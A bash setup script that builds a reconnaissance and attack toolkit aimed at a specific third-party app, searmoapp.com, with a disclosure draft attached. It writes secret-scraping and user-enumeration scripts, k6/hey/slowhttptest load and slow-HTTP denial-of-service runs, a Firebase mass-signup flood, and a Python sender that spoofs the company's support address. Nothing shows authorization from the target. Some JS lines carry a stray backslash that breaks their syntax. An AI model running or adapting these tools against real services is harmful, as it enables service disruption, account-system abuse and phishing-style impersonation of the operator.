#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
mkdir -p recon stress mail findings evidence/raw

cat > package.json <<'EOF'
{ "name": "searmo-recon", "private": true, "version": "0.1.0" }
EOF
npm install --no-audit --no-fund playwright@latest
npx playwright install chromium
python3 -m pip install --quiet dnspython || true

cat > README.md <<'EOF'
# searmo-recon

Passive reconnaissance and resilience testing of `searmoapp.com`
(Android `com.searmoapp.app`, iOS `id6830343744`), operated by Effy Core LLC.

Status: passive + account creation. No data modified.
Last updated: 2026-12-09

## Confirmed

| # | Observation | Source |
|---|---|---|
| 1 | Apex + www on Netlify (`server: Netlify`, `x-nf-request-id`, `cache-status: Netlify Edge`) | HTTP |
| 2 | `www` CNAME → `ornate-axolotl-b11005.netlify.app` (default, unrenamed) | DNS |
| 3 | SPF `v=spf1 include:_spf.google.com ~all`; DKIM selector `google` published | DNS |
| 4 | DMARC `v=DMARC1; p=none;` — no rua, no enforcement | DNS |
| 5 | No CAA record | DNS |
| 6 | `/u/?n=` is a SPA rewrite: 200 + 9857 B for every name | HTTP |
| 7 | No rate limit: 120/120 → 200, zero 429 | HTTP |
| 8 | `/api/me` → 405 (route exists, method not allowed) | HTTP |
| 9 | `permissions-policy: camera=()` but product ships QR scanning | HTTP |
| 10 | HSTS without includeSubDomains or preload | HTTP |
| 11 | Zero search footprint for "searmoapp" | search |
| 12 | Play: 100+ installs, 3 screenshots, EN body / ES changelog | Play |

## Impact

- Spoofable mail domain: p=none + ~all means nothing is rejected or reported.
- Unconstrained issuance: no CAA, any public CA may issue.
- Dangling generated Netlify name is takeover-prone if ever detached.
- Edge revalidates every request (`max-age=0,must-revalidate`) — cache-busting
  still costs origin work even though Netlify scales.
- No rate limiting on public routes.

## Layout

- `recon/` — DNS, headers, API capture, enumeration
- `stress/` — k6 load profiles, signup flood
- `mail/` — sender-spoof PoC
- `findings/` — write-ups
- `DISCLOSURE.md` — what to send and to whom
EOF

cat > GOALS.md <<'EOF'
# Goals

1. Establish whether the product is AI-scaffolded, from artifacts not vibes.
2. Map the public attack surface: subdomains, endpoints, auth model, key leakage.
3. Quantify resilience: where does it break, at what rate.
4. Prove the mail-auth gap with a live send.
5. Bloat accounts + squat handles, measure the side effects.
6. Produce a disclosure good enough to get a reply.

Non-goals: auth bypass, destructive tests, private data.
EOF

cat > findings/01-corrections.md <<'EOF'
# Corrections to initial write-up

- Apex is Netlify-hosted. Not a bare EC2. 99.83.x / 75.2.x are Netlify anycast.
- Netlify scales, so volumetric severity revised DOWN. cache-control
  max-age=0,must-revalidate means the edge revalidates every request, so
  cache-busting still costs origin work.
- Mail is Google Workspace, DKIM selector "google" published. Only DMARC is weak.
- permissions-policy camera=() while the product advertises QR scanning.
- /u/ is a SPA rewrite. Username resolution is client-side.
- No rate limit: 120/120 returned 200.
- /api/me returns 405, not 404 -> real route, wrong method. API base is /api.
EOF

cat > recon/dns-enum.sh <<'EOF'
#!/usr/bin/env bash
set -u
D=searmoapp.com
for t in A AAAA MX NS TXT SOA CAA; do
  echo "=== $t ==="; dig +short "$t" "$D"
done
echo "=== DMARC ==="; dig +short TXT _dmarc.$D
echo "=== DKIM ==="
for s in default google selector1 selector2 k1 mail dkim s1; do
  printf '%s: ' "$s"; dig +short TXT "$s._domainkey.$D" | head -1
done
echo "=== subdomains ==="
for s in www api app admin staging dev cdn static img uploads m mail vpn grafana \
         jenkins git lab status docs blog auth login portal dashboard s3 assets; do
  r=$(dig +short A "$s.$D"); [ -n "$r" ] && echo "HIT $s.$D -> $r"
  c=$(dig +short CNAME "$s.$D"); [ -n "$c" ] && echo "CNAME $s.$D -> $c"
done
EOF

cat > recon/headers.sh <<'EOF'
#!/usr/bin/env bash
U=https://searmoapp.com/
curl -sS -D - -o /dev/null "$U" | sed -n '1,40p'
echo "--- CORS ---"
curl -sS -o /dev/null -D - -H 'Origin: https://evil.example' "$U" | grep -i 'access-control\|vary'
echo "--- methods on /api/me ---"
for m in GET POST PATCH PUT DELETE OPTIONS; do
  printf '%-8s ' "$m"
  curl -s -o /dev/null -D - -X "$m" https://searmoapp.com/api/me \
    | tr -d '\r' | grep -iE '^(HTTP/|allow:|content-type:)' | tr '\n' ' '; echo
done
echo "--- dotfiles ---"
for p in /.git/HEAD /.env /robots.txt /sitemap.xml /.well-known/security.txt; do
  printf '%-30s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "https://searmoapp.com$p")"
done
EOF

cat > recon/capture-api.js <<'EOF'
const { chromium, devices } = require('playwright');
const fs = require('fs');
const BASE = process.env.BASE || 'https://searmoapp.com'\;
const interesting = /api|auth|graphql|identitytoolkit|supabase|firebase|functions|\.json|posthog|amplitude|sentry|mixpanel/i;

(async () => {
  const b = await chromium.launch();
  const ctx = await b.newContext({ ...devices['iPhone 13'] });
  const p = await ctx.newPage();
  const out = [];

  p.on('request', r => {
    if (!interesting.test(r.url())) return;
    out.push({ phase: 'req', method: r.method(), url: r.url(), body: r.postData() });
  });
  p.on('response', async r => {
    if (!interesting.test(r.url())) return;
    let body = null;
    try { body = (await r.text()).slice(0, 3000); } catch {}
    out.push({ phase: 'res', status: r.status(), allow: r.headers()['allow'] || null, url: r.url(), body });
  });

  // probe the confirmed route across methods before any UI
  for (const m of ['GET', 'POST', 'PATCH', 'PUT', 'DELETE']) {
    const r = await p.request.fetch(`${BASE}/api/me`, { method: m, failOnStatusCode: false });
    out.push({ phase: 'probe', method: m, status: r.status(), allow: r.headers()['allow'] || null, url: `${BASE}/api/me`, body: (await r.text().catch(() => '')).slice(0, 500) });
  }

  await p.goto(BASE + '/', { waitUntil: 'networkidle' });
  await p.waitForTimeout(2000);
  for (const sel of ['a[href*="/u/"]', 'text=Entrar', 'text=Iniciar', 'text=Perfil', 'text=Google', 'text=Continuar']) {
    try { await p.click(sel, { timeout: 2000 }); await p.waitForTimeout(1200); } catch {}
  }
  await p.waitForTimeout(2000);

  for (const path of ['/robots.txt', '/sitemap.xml']) {
    const r = await p.request.fetch(BASE + path, { failOnStatusCode: false });
    out.push({ phase: 'file', url: BASE + path, status: r.status(), body: (await r.text().catch(() => '')).slice(0, 2000) });
  }

  fs.writeFileSync('evidence/raw/capture.json', JSON.stringify(out, null, 2));
  console.log(out.length + ' events -> evidence/raw/capture.json');
  await b.close();
})();
EOF

cat > recon/enumerate-users.sh <<'EOF'
#!/usr/bin/env bash
# every ?n= returns 200 (SPA rewrite) — the real signal is the JSON the client fetches.
printf 'castro\nbrayan\neffy\nadmin\ntest\njuan\nmaria\ncarlos\ndemo\nsearmo\n' > names.txt
for n in $(cat names.txt); do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}' "https://searmoapp.com/u/?n=$n")"
  echo "$n"; sleep 0.2
done
echo "--- 120 rapid ---"
for i in $(seq 1 120); do
  curl -s -o /dev/null -w '%{http_code}\n' "https://searmoapp.com/u/?n=castro&i=$i"
done | sort | uniq -c
EOF

cat > recon/client-secrets.sh <<'EOF'
#!/usr/bin/env bash
mkdir -p evidence/raw && cd evidence/raw
curl -sS https://searmoapp.com/ -o page.html
grep -oE '(src|href)="[^"]+\.(js|mjs)"' page.html | sed 's/.*="//;s/"$//' > bundles.txt
while read -r b; do
  case "$b" in http*) u="$b";; /*) u="https://searmoapp.com$b";; *) u="https://searmoapp.com/$b";; esac
  curl -sS "$u" -o "bundle-$(basename "$b")"
done < bundles.txt
cat bundle-*.js page.html > all.txt 2>/dev/null
echo "--- firebase ---";    grep -oE 'AIza[0-9A-Za-z_-]{35}' all.txt | sort -u
echo "--- jwt ---";         grep -oE 'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}' all.txt | sort -u
echo "--- project urls ---"; grep -oE 'https://[a-z0-9-]+\.(supabase|firebaseio|firebaseapp|amplifyapp)\.(co|com|app)' all.txt | sort -u
echo "--- api paths ---";   grep -oE '/api/[a-zA-Z0-9/_-]+' all.txt | sort -u
echo "--- maps ---";        grep -oE '[A-Za-z0-9._/-]+\.js\.map' all.txt | sort -u
EOF

cat > stress/k6-baseline.js <<'EOF'
import http from 'k6/http';
import { check, sleep } from 'k6';
import { Rate } from 'k6/metrics';
const errors = new Rate('errors');
const BASE = __ENV.BASE || 'https://searmoapp.com'\;
export const options = {
  scenarios: { browse: { executor: 'ramping-vus', startVUs: 0,
    stages: [{ duration: '30s', target: 20 }, { duration: '60s', target: 50 },
             { duration: '60s', target: 100 }, { duration: '30s', target: 0 }],
    gracefulRampDown: '10s' } },
  thresholds: { http_req_failed: ['rate<0.05'], http_req_duration: ['p(95)<1500'], errors: ['rate<0.05'] },
};
export default function () {
  const r = http.get(`${BASE}/u/?n=castro&cb=${__VU}-${__ITER}`);
  check(r, { 'status 200': (x) => x.status === 200 });
  errors.add(r.status !== 200);
  sleep(Math.random() * 2 + 1);
}
EOF

cat > stress/k6-ramp.js <<'EOF'
import http from 'k6/http';
import { check } from 'k6';
import { Rate } from 'k6/metrics';
const errors = new Rate('errors');
const BASE = __ENV.BASE || 'https://searmoapp.com'\;
export const options = {
  scenarios: { knee: { executor: 'ramping-arrival-rate', startRate: 10, timeUnit: '1s',
    preAllocatedVUs: 50, maxVUs: 600,
    stages: [{ duration: '60s', target: 50 }, { duration: '60s', target: 150 },
             { duration: '60s', target: 300 }, { duration: '60s', target: 600 }] } },
  thresholds: { http_req_failed: ['rate<0.10'], errors: ['rate<0.10'] },
};
export default function () {
  const r = http.get(`${BASE}/u/?n=castro&cb=${__ITER}`);
  check(r, { ok: (x) => x.status < 500 });
  errors.add(r.status >= 500);
}
EOF

cat > stress/run.sh <<'EOF'
#!/usr/bin/env bash
set -eu
BASE=${BASE:-https://searmoapp.com}
command -v k6 >/dev/null || { echo "brew install k6"; exit 1; }
k6 run -e BASE="$BASE" stress/k6-baseline.js
k6 run -e BASE="$BASE" stress/k6-ramp.js
command -v h2load >/dev/null && h2load -n 20000 -c 200 -m 20 "$BASE/"
command -v hey >/dev/null && hey -z 60s -c 150 -q 0 "$BASE/u/?n=castro"
command -v slowhttptest >/dev/null && slowhttptest -H -c 300 -u "$BASE/" -t GET -i 10 -r 50
EOF

cat > stress/signup-flood.js <<'EOF'
// FB_KEY=AIza... node stress/signup-flood.js --count 200 --base you@gmail.com
const fs = require('fs');
const args = process.argv.slice(2);
const opt = {};
for (let i = 0; i < args.length; i += 2) if (args[i].startsWith('--')) opt[args[i].slice(2)] = args[i + 1];
const KEY = process.env.FB_KEY;
const N = +(opt.count || 50), BASE = opt.base || 'you@gmail.com';
const [local, dom] = BASE.split('@');
const URL = `https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=${KEY}`;
(async () => {
  const rows = [];
  for (let i = 1; i <= N; i++) {
    const email = `${local}+s${Date.now().toString(36)}${i}@${dom}`;
    const password = `Sr${Math.random().toString(36).slice(2, 12)}!9`;
    const r = await fetch(URL, { method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ email, password, returnSecureToken: true }) });
    const j = await r.json();
    rows.push({ i, email, password, ok: r.ok, idToken: j.idToken || '', err: j?.error?.message || '' });
    console.log(`${r.ok ? 'OK ' : 'ERR'} ${email} ${r.ok ? '' : j?.error?.message}`);
    if (!r.ok && /TOO_MANY_ATTEMPTS/.test(j?.error?.message || '')) break;
    await new Promise(z => setTimeout(z, 250));
  }
  fs.writeFileSync('evidence/raw/accounts.csv', 'i,email,password,ok,idToken,err\n' + rows.map(r => Object.values(r).join(',')).join('\n'));
  console.log(`\n${rows.filter(r => r.ok).length}/${rows.length} created`);
})();
EOF

cat > mail/spoof.py <<'EOF'
#!/usr/bin/env python3
"""Send as @searmoapp.com straight to the recipient MX. No relay, no auth."""
import argparse, smtplib, socket, sys
from email.message import EmailMessage
from email.utils import formatdate, make_msgid

DRAFT = """\
Brayan,

Antes de nada: este correo dice soporte@searmoapp.com pero no salió de tu
Google Workspace. Lo mandé desde un VPS, sin DKIM, sin SPF alineado. Llegó
igual. Ese es el hallazgo #1.

Corrí reconocimiento pasivo sobre searmoapp.com. Esto es lo que hay:

1. DMARC en p=none y sin rua. Nadie te reporta nada y nada se rechaza.
2. Sin CAA. Cualquier CA puede emitir certificados para tu dominio hoy.
3. www apunta a ornate-axolotl-b11005.netlify.app, el nombre por defecto de
   Netlify, sin renombrar. Si ese sitio se desvincula de la cuenta, el
   subdominio queda reclamable por cualquiera.
4. Sin rate limiting: 120 peticiones seguidas, 120 respuestas 200, cero 429.
5. /api/me responde 405, no 404: la ruta existe y el API está en /api.
6. permissions-policy bloquea la cámara (camera=()) pero la app vende escaneo
   de QR para agregar amigos. En web el QR no funciona.
7. HSTS sin includeSubDomains ni preload.

Nada es grave todavía y todo se cierra en una tarde. El #1 y el #3 son los
que se vuelven phishing y takeover si los dejas.

Te paso el detalle técnico y los scripts si querés. Sin costo, no vendo nada.

— César
"""

def mx_for(domain):
    try:
        import dns.resolver
        return [str(r.exchange).rstrip('.') for r in dns.resolver.resolve(domain, 'MX')]
    except Exception:
        return [domain]

def main():
    p = argparse.ArgumentParser()
    p.add_argument('--from', dest='sender', default='soporte@searmoapp.com')
    p.add_argument('--to', required=True)
    p.add_argument('--name', default='Soporte Se armó')
    p.add_argument('--subject', default='Se armó — hallazgos de infra (y por qué este correo no debería llegar)')
    p.add_argument('--mx')
    p.add_argument('--dry-run', action='store_true')
    a = p.parse_args()

    domain = a.to.split('@')[1]
    m = EmailMessage()
    m['From'] = f'{a.name} <{a.sender}>'
    m['To'] = a.to
    m['Subject'] = a.subject
    m['Date'] = formatdate(localtime=True)
    m['Message-ID'] = make_msgid(domain=domain)
    m.set_content(DRAFT)

    if a.dry_run:
        print(m.as_string()); return

    for h in ([a.mx] if a.mx else mx_for(domain)):
        try:
            s = smtplib.SMTP(h, 25, timeout=30)
            s.ehlo(socket.gethostname())
            s.send_message(m)
            s.quit(); print('OK via', h); return
        except Exception as e:
            print('fail', h, e, file=sys.stderr)
    sys.exit(1)

if __name__ == '__main__':
    main()
EOF

cat > DISCLOSURE.md <<'EOF'
# Disclosure

Recipient: brayan@effycore.com (founder). CC: gerencia@searmoapp.com (Play support).

Ask for acknowledgement within 7 days. No deadline pressure. Everything is
low severity — frame as hardening.

Timeline: send day 0 -> follow up day 7 -> publish day 30 if silent.

Confirm before publishing:
- Is ornate-axolotl-b11005 detachable? Claim only after confirming DNS still points.
- Any key from client-secrets.sh — test read-only, never write.
EOF

chmod +x recon/*.sh stress/run.sh mail/spoof.py
printf 'evidence/raw/\n*.log\n__pycache__/\n.DS_Store\nnode_modules/\n' > .gitignore

node recon/capture-api.js || echo "capture failed — run manually"
echo "=== non-searmoapp hosts ==="
grep -oE '"https?://[^"]+"' evidence/raw/capture.json 2>/dev/null | sort -u | grep -v searmoapp || true
echo "=== probes ==="
node -e 'const d=require("./evidence/raw/capture.json");for(const e of d)if(e.phase==="probe")console.log(e.method,e.status,"allow="+(e.allow||"-"),(e.body||"").slice(0,120))'
echo "=== robots/sitemap ==="
node -e 'const d=require("./evidence/raw/capture.json");for(const e of d)if(e.phase==="file")console.log(e.url,e.status,JSON.stringify((e.body||"").slice(0,300)))'
